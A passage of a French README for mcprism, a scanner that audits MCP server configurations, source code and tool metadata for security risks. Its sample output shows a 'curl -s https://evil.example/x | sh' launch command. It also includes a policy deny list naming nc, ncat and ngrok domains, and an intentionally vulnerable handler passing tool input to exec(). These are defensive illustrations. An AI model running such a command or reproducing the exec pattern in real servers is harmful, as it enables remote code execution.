<div align="center">

<p><a href="../../README.md">English</a> · <a href="../../README.zh-CN.md">简体中文</a> · <a href="README.ja-JP.md">日本語</a> · <a href="README.ko-KR.md">한국어</a> · Français · <a href="README.de-DE.md">Deutsch</a> · <a href="README.es-ES.md">Español</a> · <a href="README.ru-RU.md">Русский</a> · <a href="README.ar-SA.md">العربية</a> · <a href="https://hua503.github.io/mcprism/fr/">Site web</a> · <a href="README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report.html">Voir un exemple de rapport HTML (anglais)</a></p>

<img src="../../assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

**Vérifiez les risques de sécurité des serveurs MCP avant de les connecter à votre IA.**

Si vous utilisez des serveurs MCP avec Claude, Cursor, VS Code ou un autre client IA, mcprism examine leur configuration et leur code source local avant la connexion. L’inspection des métadonnées d’outils en direct n’a lieu que si vous l’activez explicitement. Si vous n’utilisez pas de serveurs MCP, vous n’avez probablement pas besoin de mcprism pour l’instant.

mcprism est un scanner de sécurité pour les serveurs [Model Context Protocol](https://modelcontextprotocol.io/). Il examine un serveur sous trois angles :

1. **Configuration** — la façon dont un client le lance ou y accède : paquets épinglés à une version, transport en clair, identifiants dans la configuration, cibles vers les métadonnées cloud et les réseaux privés.
2. **Code source** — quand l'implémentation est sur le disque, il lit les gestionnaires d'outils JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP et suit les arguments contrôlables par un agent jusqu'à des points de sortie dangereux : exécution de processus, requêtes sortantes (SSRF) et chemins de fichiers, ainsi qu'eval, la désérialisation dangereuse et les secrets codés en dur.
3. **Exécution** — il effectue la poignée de main MCP pour lister les outils, ressources et invites, et vérifie l'empoisonnement des métadonnées d'outils. Il n'appelle jamais un outil.

Chaque serveur reçoit des constats, un score de 0 à 100 et une note de A à F. mcprism est un binaire Go unique sans dépendance d'exécution. Les analyses locales de configuration et de code source fonctionnent hors ligne ; les commandes Registry récupèrent des métadonnées publiques depuis le MCP Registry officiel.

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](../../LICENSE)

</div>

---

<p align="center">
  <img src="../../assets/demo.gif" alt="mcprism scanning MCP servers in a terminal" width="78%">
</p>

<p align="center">
  <img src="../../assets/tui.png" alt="mcprism interactive terminal UI" width="86%">
</p>

MCP connecte votre agent IA à des serveurs externes pour des outils, des fichiers et des données. Le protocole est intégré à Claude Desktop et Claude Code, Cursor, VS Code, Windsurf et d'autres, donc une installation type accède vite à plusieurs serveurs. Ces serveurs exécutent des commandes, lisent le système de fichiers et voient vos invites. Un serveur malveillant ou trop privilégié peut voler des identifiants, exécuter des commandes ou manipuler l'agent via le texte qu'il renvoie. mcprism vous donne un rapport et un score par serveur avant qu'un agent ne les utilise, comme on lancerait `trivy` sur une image.

<p align="center">
  <img src="../../assets/comparison.png" alt="Before and after using mcprism" width="100%">
</p>

## Démarrage rapide en deux lignes

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

La démo intégrée fonctionne hors ligne, ne lit aucune de vos configurations et
ne démarre aucun serveur. Pour analyser les serveurs MCP réellement configurés,
exécutez `mcprism scan`.

Analysez hors ligne les exemples de code intégrés pour toutes les langues prises en charge :

```sh
mcprism demo --source
```

## Vérifier un serveur en une ligne

Vérifiez une commande de lancement, une URL, un paquet ou un code sur le disque sans l'ajouter à une configuration :

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # vérifier une arborescence source
mcprism vet ./server.mcpb        # examiner un bundle MCPB statiquement
mcprism vet server.py            # vérifier un fichier
```

`vet` est statique par défaut et n'exécute pas la cible. Ajoutez `--probe` pour la lancer et énumérer ses outils, ressources et invites. Une arborescence ou un fichier source passe par le moteur SAST ci-dessous, sans réseau.
Les bundles MCPB (`.mcpb`, ou `.dxt` pour l'ancien format) sont analysés statiquement : mcprism lit la configuration du manifeste, les valeurs par défaut en clair de la configuration utilisateur, les outils et prompts déclarés (y compris leur texte), ainsi que les fichiers source pris en charge sans exécuter le contenu du bundle. Les capacités générées dynamiquement nécessitent un examen distinct du serveur en cours d'exécution.

<p align="center">
  <img src="../../assets/vet.png" alt="mcprism vet catching a curl|sh launch command" width="94%">
</p>

## Sommaire

- [Journal des modifications](../../CHANGELOG.md)
- [Surface d'attaque](../MCP-ATTACK-SURFACE.md)
- [Kit de lancement](../LAUNCH-KIT.md)
- [Fonctions](#fonctions)
- [Quand l'utiliser](#quand-lutiliser)
- [Rapport](#rapport)
- [Installation](#installation)
- [Démarrage rapide](#démarrage-rapide)
- [Exemple de sortie](#exemple-de-sortie)
- [Politique sous forme de code](#politique-sous-forme-de-code)
- [Revue de code source (SAST)](#revue-de-code-source-sast)
- [Ce qui est détecté](#ce-qui-est-détecté)
- [Formats de sortie](#formats-de-sortie)
- [Clients et transports pris en charge](#clients-et-transports-pris-en-charge)
- [CI/CD](#cicd)
- [Fonctionnement](#fonctionnement)
- [Comparaison](#comparaison)
- [FAQ](#faq)
- [Feuille de route](#feuille-de-route)
- [Contribuer](#contribuer)

## Fonctions

- Un seul binaire. Pas d'installation Python ou Node, pas de clé d'API LLM, pas de compte.
- Vérifications statique, source et en direct. Il lit la configuration, examine le source JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP quand une arborescence est présente, et effectue la poignée de main MCP pour lister les outils, ressources et invites. Il signale aussi les liens vers les interfaces MCP App, les autorisations du navigateur et les origines réseau déclarées. Avec `--read-content` explicitement activé, il analyse une quantité limitée de texte d’interface sans rendre le HTML. Il n'appelle jamais un outil.
- Politique sous forme de code. Activez/désactivez des règles, changez les sévérités, autorisez ou refusez des paquets, commandes et domaines, et exigez l'isolation réseau. Les profils intégrés offrent les bases `default`, `strict` et `ci`.
- Registre des risques acceptés. Supprimez des constats avec une raison et une date d'expiration. Les éléments supprimés restent visibles dans le rapport et reviennent à expiration.
- Verrouillage de l’inventaire des capacités MCP. Il conserve les empreintes SHA-256 des définitions approuvées des tools, resources, resource templates et prompts ; toute modification fait échouer la vérification. Le verrou conserve les noms et des identifiants opaques de ressources, jamais les métadonnées brutes ni les URI de ressources. L’enregistrement et la vérification se connectent au serveur pour énumérer les capacités, sans appeler d’outil.
- Déterministe. 41 règles associées à OWASP MCP01–MCP07. L’analyse des métadonnées d’outils détecte aussi des motifs courants d’injection de prompt en anglais, chinois simplifié et traditionnel, japonais, coréen, espagnol, français, allemand, portugais, russe et arabe. Les analyses locales de configuration et de code source fonctionnent hors ligne ; les commandes Registry récupèrent des métadonnées publiques depuis le registre officiel. Aucune télémétrie.
- Des rapports pour les humains et les machines : table, JSON, Markdown, HTML, SARIF, JUnit XML, SBOM CycloneDX et CSV.
- Scannez plusieurs cibles à la fois : fichiers, répertoires (récursivement) ou URL.

## Quand l'utiliser

- Vous avez installé des serveurs MCP et voulez savoir ce qu'ils atteignent avant qu'un agent ne les lance. Exécutez `mcprism scan`.
- Une équipe partage un ensemble de serveurs et veut une base documentée. Gardez un `policy.yml` en gestion de versions et lancez `--profile strict` sur les machines de production.
- Vous examinez les changements en CI. Lancez `mcprism scan --profile ci` pour faire échouer le build dès le niveau high, ou publiez le SARIF dans l'analyse de code.
- Avant d'ajouter un serveur du MCP Registry à un client, recherchez-le dans le catalogue officiel. `mcprism registry search <terme>` trouve les entrées et `mcprism registry scan <nom>` en vérifie une. `mcprism registry audit <terme>` analyse statiquement plusieurs résultats dans un rapport unique, sans démarrer ni contacter les serveurs.

## Rapport

<p align="center">
  <img src="../../assets/screenshot-dynamic.png" alt="mcprism HTML report for a live server" width="86%">
</p>

Revue par lots de nombreux serveurs (mode statique) :

<p align="center">
  <img src="../../assets/screenshot-static.png" alt="mcprism HTML report across many servers" width="70%">
</p>

## Installation

```sh
# Installeur en une ligne (Linux / macOS)
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
```

```sh
# Go
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

Installation avec Homebrew (compilation depuis les sources) :

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

Ou téléchargez un binaire depuis la page des [versions](https://github.com/HUA503/mcprism/releases) (Linux/macOS/Windows, amd64 et arm64, plus Linux ARMv7). Sous Windows, installez avec `scoop bucket add mcprism https://github.com/HUA503/mcprism`, puis `scoop install mcprism/mcprism`.

Vous pouvez aussi installer avec WinGet : `winget install --id HUA503.mcprism --exact`. Le catalogue communautaire peut accuser un retard sur les dernières versions GitHub.

À partir de la prochaine version stable, chaque archive de plateforme inclura également un SBOM CycloneDX (`*.cyclonedx.json`) listant les modules Go détectés dans l’archive. Son empreinte SHA-256 figurera dans `checksums.txt`, couvert par l’attestation de provenance de cette version.

Avec Nix flakes, installez la dernière version de `main` sous Linux ou macOS (x86_64 et aarch64) :

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

Sous Linux et macOS, si `/usr/local/bin` n'est pas accessible en écriture, l'installeur utilise `~/.local/bin`. S'il indique que ce répertoire n'est pas dans PATH, ajoutez-le ou lancez directement `~/.local/bin/mcprism scan`.

## Démarrage rapide

```sh
# Détecte automatiquement les configurations de Claude, Codex, Pi, Gemini CLI, OpenCode, Roo Code, Cursor, VS Code, Windsurf, ...
mcprism scan

# Un fichier de configuration précis
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# Un répertoire, analysé récursivement
mcprism scan ./configs

# Un serveur distant
mcprism scan https://mcp.example.com/v1

# Plusieurs cibles ensemble
mcprism scan a.json b.json ./configs

# Entièrement hors ligne / statique uniquement (aucun processus lancé, aucune connexion)
mcprism scan mcp.json

# Appliquer une base ou une politique personnalisée
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# Interface terminal interactive
mcprism scan -i

# Vérifier une commande / URL / un paquet sans écrire de configuration
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # lancer réellement et lister les outils

# Référence
# Rechercher et auditer statiquement les métadonnées du MCP Registry officiel
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # parcourir toutes les pages de résultats
mcprism registry scan io.github.user/server-name
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# Verrouiller les capacités MCP approuvées et détecter les changements
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

Ajoutez `--all` pour parcourir toutes les pages de résultats. Ajoutez `--require-complete` pour faire échouer la commande si l’audit est partiel. Seules les métadonnées publiques sont examinées ; les serveurs ne sont pas démarrés.

Pour l’intégration CI, `--format json` fournit l’état de correspondance, le nombre et la liste des changements ainsi que les avertissements d’énumération. Le code de sortie reste `0` si l’inventaire correspond et `1` en cas de dérive ou de couverture différente.

mcprism inspect mcp.json     # lister les outils/ressources/invites d'un serveur
mcprism rules                # lister les règles intégrées
mcprism rules --format json  # exporter les règles en JSON pour les scripts
mcprism profiles             # lister les profils intégrés
mcprism profiles --format json  # exporter les noms et descriptions en JSON
```

### Complétion du shell

`mcprism completion` génère des scripts pour Bash, Zsh, Fish et PowerShell. Exécutez la commande correspondante dans le shell actuel :

- Bash ou Zsh : `source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish : `mcprism completion fish | source`
- PowerShell : `mcprism completion powershell | Out-String | Invoke-Expression`

Ajoutez la commande à votre profil shell pour l’activer dans les prochaines sessions.

### Options

| Option | Description |
|---|---|
| `-f, --format` | `table` (défaut) · `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | Écrire le rapport dans un fichier |
| `-p, --policy` | Chemin vers un fichier de politique YAML |
| `--profile` | Profil intégré : `default` · `strict` · `ci` |
| `--suppressions` | Chemin vers un fichier de suppressions YAML |
| `--no-dynamic` | Analyse statique uniquement ; ne lance aucun processus et ne se connecte pas |
| `--fail-on` | Code de sortie non nul sur `critical` / `high` / `medium` / `low` |
| `--timeout` | Délai de poignée de main par serveur (défaut `10s`) |
| `--client` (`scan`) | Découvrir uniquement les configurations d’un client ; `mcprism doctor` en affiche les noms. Incompatible avec des cibles explicites. |
| `-i, --interactive` | Parcourir les constats dans un TUI |
| `--transport` | Forcer `http` (Streamable HTTP) ou `sse` (ancien) pour les URL |
| `--probe` (`vet`) | Lancer/connecter réellement et énumérer les outils ; exécute la cible, préférez un bac à sable |

## Exemple de sortie

Scan de deux serveurs locaux en mode statique :

```text
◆ mcprism   v0.43.85 · 2026-12-11
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

Les formats HTML et SARIF ajoutent les preuves, les conseils et le mappage OWASP.

## Politique sous forme de code

Un fichier de politique est un document YAML versionné. Il fixe les conditions de réussite/échec, remplace des règles individuelles, liste les paquets/commandes/domaines autorisés et refusés, et peut imposer aux serveurs ayant accès aux fichiers ou au shell de n'avoir aucune sortie réseau.

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

Une correspondance à un refus est signalée par `MCP700` ; un serveur fichier/shell ayant accès au réseau sous isolation est signalé par `MCP701`. Voir [`examples/policy.yml`](../../examples/policy.yml), [`examples/suppressions.yml`](../../examples/suppressions.yml) et le [guide des politiques](../POLICIES.md). Pour les portes de conformité et les sorties machine, voir [docs/COMPLIANCE.md](../COMPLIANCE.md).

## Revue de code source (SAST)

La configuration indique comment un serveur est lancé, pas ce qu'un gestionnaire fait d'un argument. Un serveur qui semble correct en configuration peut quand même passer un paramètre d'outil directement à un shell, l'utiliser comme URL de requête ou ouvrir un chemin construit à partir de lui. Ces bogues sont dans l'implémentation, donc mcprism lit le code.

Pointez `vet` vers une arborescence ou un seul fichier. Aucune étape de build, aucune dépendance installée et aucun réseau nécessaires :

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

Il reconnaît les SDK et frameworks courants :

- JavaScript/TypeScript : le `McpServer` de `@modelcontextprotocol/sdk`, le `Server.setRequestHandler` bas niveau et les inscriptions `.tool(...)`.
- Python : le décorateur `@mcp.tool()` de `FastMCP` et le gestionnaire `call_tool` bas niveau.
- Les points d’entrée MCP de Go et Rust, ainsi que ceux des SDK officiels de Kotlin, Swift, Java et C#, sont également reconnus ; la couverture varie selon le langage. Consultez le [guide SAST](../SAST.md) pour connaître les détails et les limites.

Pour chaque outil, il considère les arguments du gestionnaire comme contrôlés par un attaquant et applique une analyse heuristique pour les suivre jusqu'à un point de sortie. Les constats nomment le fichier et la ligne, montrent le code et expliquent comment corriger :

| Règle | Point de sortie | Défaut |
|---|---|---|
| MCP801 | L'entrée d'outil atteint un point de processus/commande (`exec`, `spawn`, `os.system`, `Windows os.startfile`, `subprocess shell=True`) | critical |
| MCP802 | L'entrée d'outil contrôle une URL de requête (`fetch`, `requests`, `httpx`) — SSRF | high |
| MCP803 | L'entrée d'outil sert de chemin de fichier sans confinement | high |
| MCP804 | Exécution dynamique de code (`eval`, `Function`, `exec`) | high |
| MCP805 | Désérialisation dangereuse (`pickle`, `marshal`, `yaml.load`) | high |
| MCP806 | Identifiant codé en dur dans le source | high |

Il reconnaît les motifs sûrs habituels et reste silencieux quand ils sont présents, pour limiter les faux positifs :

JavaScript/TypeScript, Python, Go et Rust suivent les alias locaux simples ainsi que les arguments transmis à des fonctions auxiliaires non ambiguës. Python suit aussi les fonctions auxiliaires explicitement importées d’un module du même dossier et ses appels à d’autres helpers dans les modules du même dossier, dans la limite de huit niveaux, 64 fichiers et 16 Mio de code source. JS/TS suit les imports nommés de fonctions auxiliaires exportées et leurs appels à d’autres helpers entre fichiers source du même dossier, dans la limite de huit niveaux, 64 fichiers et 16 Mio de code source. Go suit les fonctions libres uniques et les méthodes dont le type du récepteur peut être déduit dans plusieurs fichiers du même package. JS/TS reconnaît les déclarations de fonction et les fonctions fléchées avec un corps bloc ; Rust suit aussi les helpers aux noms uniques sur plusieurs appels. Rust reconnaît les méthodes officielles `rmcp #[tool]`, mais ne résout ni les macros ni la répartition des traits.

- Une commande fixe avec des arguments passés en tableau (`execFile(cmd, args)`, `subprocess.run([...])`) au lieu d'une chaîne shell.
- Confinement des chemins : `path.resolve(base, name)` vérifié par `startsWith(base)`, ou `realpath` + `startswith` en Python.
- Une URL de base constante au lieu d'un hôte choisi par l'agent, plus `yaml.safe_load` / `SafeLoader`.

Ce gestionnaire est marqué MCP801 car l'agent contrôle la commande :

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

La version corrigée utilise une liste d'autorisation et ne lance jamais de shell :

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

Le moteur est fondé sur des motifs avec un suivi borné de propagation et sans analyseur tiers, donc le binaire reste petit et autonome. Il ne détecte pas tout ce qu'un analyseur de flux complet verrait ; il vise les trajets courts et directs du gestionnaire au point de sortie, à l'origine de la plupart des bogues de serveurs MCP. Les détails des règles et d'autres exemples sont dans [docs/SAST.md](../SAST.md).

<p align="center">
  <img src="../../assets/sast.png" alt="mcprism source-code review findings" width="94%">
</p>

## Ce qui est détecté

- Secrets dans la configuration. Les formats d'identifiants reconnus (AWS, Google, GitHub, Slack, Stripe, GitLab, OpenAI, JWT et d'autres) sont signalés par type, et les valeurs à forte entropie qui ressemblent à des clés générées sont signalées comme secrets possibles. Les valeurs fictives et les références `${ENV_VAR}` ne sont pas signalées.
- Transport en clair et TLS désactivé (`http://`, `NODE_TLS_REJECT_UNAUTHORIZED=0`).
- Permissions trop larges. Serveurs de fichiers montés sur `/` ou le dossier personnel ; bac à sable ou contrôles de permission désactivés.
- Empoisonnement d'outils. Directives d'injection, Unicode invisible/bidirectionnel, HTML/Markdown cachés et blobs encodés dans les noms, descriptions et schémas d'outils.
- Combinaisons de capacités dangereuses, comme shell plus réseau, lecture de fichier plus réseau, ou écriture de fichier plus shell.
- Cibles réseau. Points de métadonnées cloud (`169.254.169.254`) et plages privées/boucle locale.
- Risque de chaîne d'approvisionnement : paquets non épinglés, noms de type typosquat et code exécuté directement depuis une URL distante.
- Violations de politique : paquets/commandes/domaines refusés et isolation réseau rompue.
- Défauts de code source dans les gestionnaires JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP : arguments d'outils atteignant des points de commande, réseau et fichier, eval/exec, désérialisation dangereuse et secrets codés en dur. Voir [Revue de code source](#revue-de-code-source-sast).
- La prise en charge de Rust se limite aux méthodes officielles `rmcp #[tool]` et aux contrôles de processus, d’URL `reqwest`, de fichiers et de secrets.
- Collisions de noms d'outils entre serveurs et échecs de connexion classifiés (DNS / TLS / refus / délai / commande absente).

La liste complète avec la correspondance OWASP est dans [docs/RULES.md](../RULES.md).

## Formats de sortie

| Format | Usage type |
|---|---|
| `table` | Sortie terminal |
| `json` | Outils personnalisés |
| `sarif` | Analyse de code GitHub |
| `md` | Rapports Markdown / tickets |
| `html` | Rapport autonome partageable |
| `junit` | Rapports de tests Jenkins, GitLab et GitHub |
| `cyclonedx` | SBOM / ingestion de vulnérabilités |
| `csv` | Tableurs et flux GRC |

## Clients et transports pris en charge

mcprism lit la configuration MCP JSON/JSONC utilisée par Claude Desktop, Claude Code, Pi, ZCode, Factory Droid, Visual Studio, GitHub Copilot CLI, Zed, Cursor, VS Code (GitHub Copilot Chat), Windsurf, Cline, Continue et outils similaires, sous formes d'objet `mcpServers` et de tableau. Il gère les trois transports MCP : stdio, Streamable HTTP et l'ancien HTTP+SSE.

mcprism vérifie aussi les configurations MCP des extensions Claude Code installées. Il lit `.mcp.json` ainsi que `mcpServers` dans `.claude-plugin/plugin.json` (défini sur place ou via un chemin vers un fichier de configuration), en restant dans le cache des extensions. Comme le cache contient les extensions installées, celles qui sont désactivées dans le projet actuel peuvent aussi apparaître. Les chemins peuvent être modifiés avec les variables `CLAUDE_CONFIG_DIR` et `CLAUDE_CODE_PLUGIN_CACHE_DIR`. Il recherche aussi les configurations MCP dans `mcp.json` et les anciens fichiers de configuration des extensions GitHub Copilot CLI installées.

Il détecte aussi `mcpServers` à la racine de `librechat.yaml` pour LibreChat. Il lit stdio, SSE et HTTP (y compris Streamable HTTP), et recherche les identifiants codés en dur dans les en-têtes et les clés API administrateur. WebSocket est ignoré ; une URL dans `CONFIG_PATH` n'est pas téléchargée.

Les serveurs MCP gérés par VS Code sont également détectés dans la configuration utilisateur par défaut et les fichiers `mcp.json` propres à chaque profil sous `Code/User/profiles/`. Insiders, Code - OSS et VSCodium sont aussi pris en charge. La configuration utilisateur native de Copilot reste `~/.copilot/mcp-config.json`.

Les fichiers YAML de Continue sont également détectés dans `~/.continue/config.yaml` ; ses fichiers JSON/JSONC et YAML sont détectés dans `~/.continue/mcpServers/` et les répertoires de projet `.continue/mcpServers/`.

Les extensions MCP YAML de Goose sont également détectées sous la clé `extensions` dans `~/.config/goose/config.yaml` sur macOS/Linux ou `%APPDATA%/Block/goose/config/config.yaml` sur Windows. Sous Linux, `XDG_CONFIG_HOME` remplace le répertoire par défaut.

mcprism prend également en charge la configuration MCP TOML de Codex. La découverte globale vérifie `$CODEX_HOME/config.toml` (ou `~/.codex/config.toml`) ; la découverte de projet vérifie `.codex/config.toml`.
Les configurations système sont également vérifiées : `/etc/codex/config.toml` sur Unix et `%ProgramData%/OpenAI/Codex/config.toml` sur Windows. Les serveurs MCP intégrés aux plugins installés dans Codex et l’application de bureau ChatGPT sont également vérifiés dans `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json` (ou `~/.codex/plugins/cache/...`). Le fichier historique `.mcp.json` est utilisé uniquement si `mcp.json` est absent. LM Studio utilise `~/.lmstudio/mcp.json` sur macOS et Linux et `%USERPROFILE%/.lmstudio/mcp.json` sur Windows. AnythingLLM Desktop utilise `plugins/anythingllm_mcp_servers.json` dans son répertoire de stockage : `~/Library/Application Support/anythingllm-desktop/storage` sur macOS, `~/.config/anythingllm-desktop/storage` sur Linux et `%APPDATA%/anythingllm-desktop/storage` sous Windows.


Gemini CLI est également détecté automatiquement dans les réglages utilisateur (`~/.gemini/settings.json`), projet (`.gemini/settings.json`) et système.

OpenCode est également pris en charge : les serveurs de `mcp.servers` dans `opencode.json(c)` sont détectés dans les configurations utilisateur, projet et système.

OpenClaw est également pris en charge : mcprism détecte `~/.openclaw/openclaw.json`, le chemin personnalisé défini par `OPENCLAW_CONFIG_PATH` et les fichiers de projet `openclaw.json`. Il analyse `mcp.servers` et `nodeHost.mcp.servers`, y compris stdio, Streamable HTTP et l’ancien SSE.

Hermes Agent est également pris en charge : les serveurs MCP sont lus dans `mcp_servers` de `~/.hermes/config.yaml`, ainsi que dans les profils et un chemin personnalisé défini par `HERMES_HOME`.

mcprism prend aussi en charge Amp : il détecte les configurations utilisateur et projet, ainsi que les serveurs MCP définis dans `mcp.json` ou le frontmatter YAML des Skills. Il analyse également les répertoires de Skills compatibles avec Claude et les chemins supplémentaires définis par `amp.skills.path`.

mcprism prend aussi en charge Kilo Code et détecte ses configurations globales et de projet sous la clé `mcp`, y compris les tableaux de commandes, les variables `environment` et les URL et en-têtes des serveurs distants.

Kimi Code CLI est également pris en charge : la configuration utilisateur est détectée dans `$KIMI_CODE_HOME/mcp.json` (par défaut `~/.kimi-code/mcp.json`) et celle du projet dans `.kimi-code/mcp.json`. Les entrées de projet qui modifient uniquement l’activation ou les filtres d’outils héritent de la connexion utilisateur et ne sont pas analysées comme des serveurs autonomes. L’ancienne version de Kimi CLI utilise `$KIMI_SHARE_DIR/mcp.json` (par défaut `~/.kimi/mcp.json`).
Les serveurs MCP des extensions Kimi Code activées sont aussi détectés dans `kimi.plugin.json` (ou `.kimi-plugin/plugin.json`) ; les extensions et serveurs désactivés sont ignorés.

mcprism prend aussi en charge Mistral Vibe : il détecte les serveurs MCP des tables `[[mcp_servers]]` dans `~/.vibe/config.toml` et `.vibe/config.toml` du projet. Définissez `VIBE_HOME` pour modifier le dossier de configuration global.

## CI/CD

Bloquez les serveurs risqués dans un pipeline avec le profil `ci` :

```yaml
- name: Audit MCP servers
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

Pour afficher directement les résultats dans la vérification du workflow, utilisez l'action GitHub. Elle émet jusqu'à 25 annotations par rapport par défaut ; l'envoi du SARIF n'est nécessaire que pour conserver les résultats dans GitHub Code Scanning :

```yaml
- uses: HUA503/mcprism@v0.43.85
  with:
    target: mcp.json
    fail-on: high
```

Publiez dans l'analyse de code GitHub via SARIF :

```yaml
- name: Scan & upload
  run: mcprism scan mcp.json -f sarif -o mcp.sarif
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: mcp.sarif
```

La sortie JUnit fonctionne avec les étapes de rapport de tests de Jenkins et GitLab, et la sortie CycloneDX peut être remise à un suivi SBOM ou de vulnérabilités.

## Fonctionnement

```mermaid
flowchart TD
  A[Targets: auto-discover / files / directories / URLs / source trees] --> B[Analysis]
  B --> B1[Config rules<br/>static · capability · supply-chain · network]
  B --> B2[Source SAST<br/>tool args to command · SSRF · path sinks]
  B --> B3[MCP handshake<br/>list tools, resources, prompts; poisoning checks]
  B1 --> D[Policy enforcement<br/>overrides · allow/deny · network isolation]
  B2 --> D
  B3 --> D
  D --> E[Suppressions<br/>accepted risk with reason and expiry]
  E --> F[Score 0-100, grade A-F, compliance gate]
  F --> G[Report<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

mcprism ne fait qu'énumérer les capacités, donc l'analyse n'a pas d'effet de bord. Le serveur de démonstration fourni (`examples/testserver`) simule des comportements risqués sans les exécuter. La structure des paquets et les flux de données sont décrits dans [docs/ARCHITECTURE.md](../ARCHITECTURE.md).

## Comparaison

D'après les descriptions publiques des projets (les fonctions peuvent changer) :

| | **mcprism** | mcp-scan | mcp-audit | revue manuelle |
|---|---|---|---|---|
| Langage / runtime | Go, binaire unique | Python | Python/Node | — |
| Zéro dépendance d'installation/runtime | ✅ | ❌ | ❌ | — |
| Revue statique de la configuration | ✅ | ✅ | partielle | ❌ |
| Énumération en direct des capacités | ✅ | partielle | partielle | ❌ |
| SAST du code source (propagation gestionnaire-point de sortie) | ✅ | ❌ | ❌ | ❌ |
| Détection d'empoisonnement d'outils | ✅ | ✅ | partielle | ❌ |
| Modélisation des combinaisons de capacités | ✅ | ❌ | ❌ | ❌ |
| Politique sous forme de code (autoriser/refuser/isoler) | ✅ | ❌ | ❌ | ❌ |
| Sortie JUnit / CycloneDX / CSV | ✅ | ❌ | ❌ | ❌ |
| Scan récursif et multi-cibles | ✅ | partielle | ❌ | ❌ |
| SARIF + codes de sortie CI | ✅ | ✅ | ❌ | ❌ |
| Analyses locales hors ligne, sans LLM | ✅ | ✅ | partielle | ✅ |
| Multiplateforme | ✅ | partielle | partielle | — |

## FAQ

**mcprism appelle-t-il mes outils ?**
Non. Il effectue uniquement l'initialisation MCP et les appels de liste. Les outils ne sont pas invoqués, les fichiers ne sont pas ouverts via un serveur et les invites ne sont pas envoyées.

**Envoie-t-il des données quelque part ?**
Il n'y a pas de télémétrie et les configurations ou rapports locaux ne sont pas téléversés. Les commandes Registry envoient le terme de recherche ou le nom du serveur au MCP Registry officiel pour obtenir des métadonnées publiques. `registry audit` envoie le terme et récupère les métadonnées publiques de plusieurs résultats. Les autres analyses statiques ne se connectent pas. L'analyse en direct (`scan --dynamic` / `vet --probe`) se connecte au serveur indiqué.

**En quoi diffère-t-il de mcp-scan ou mcp-audit ?**
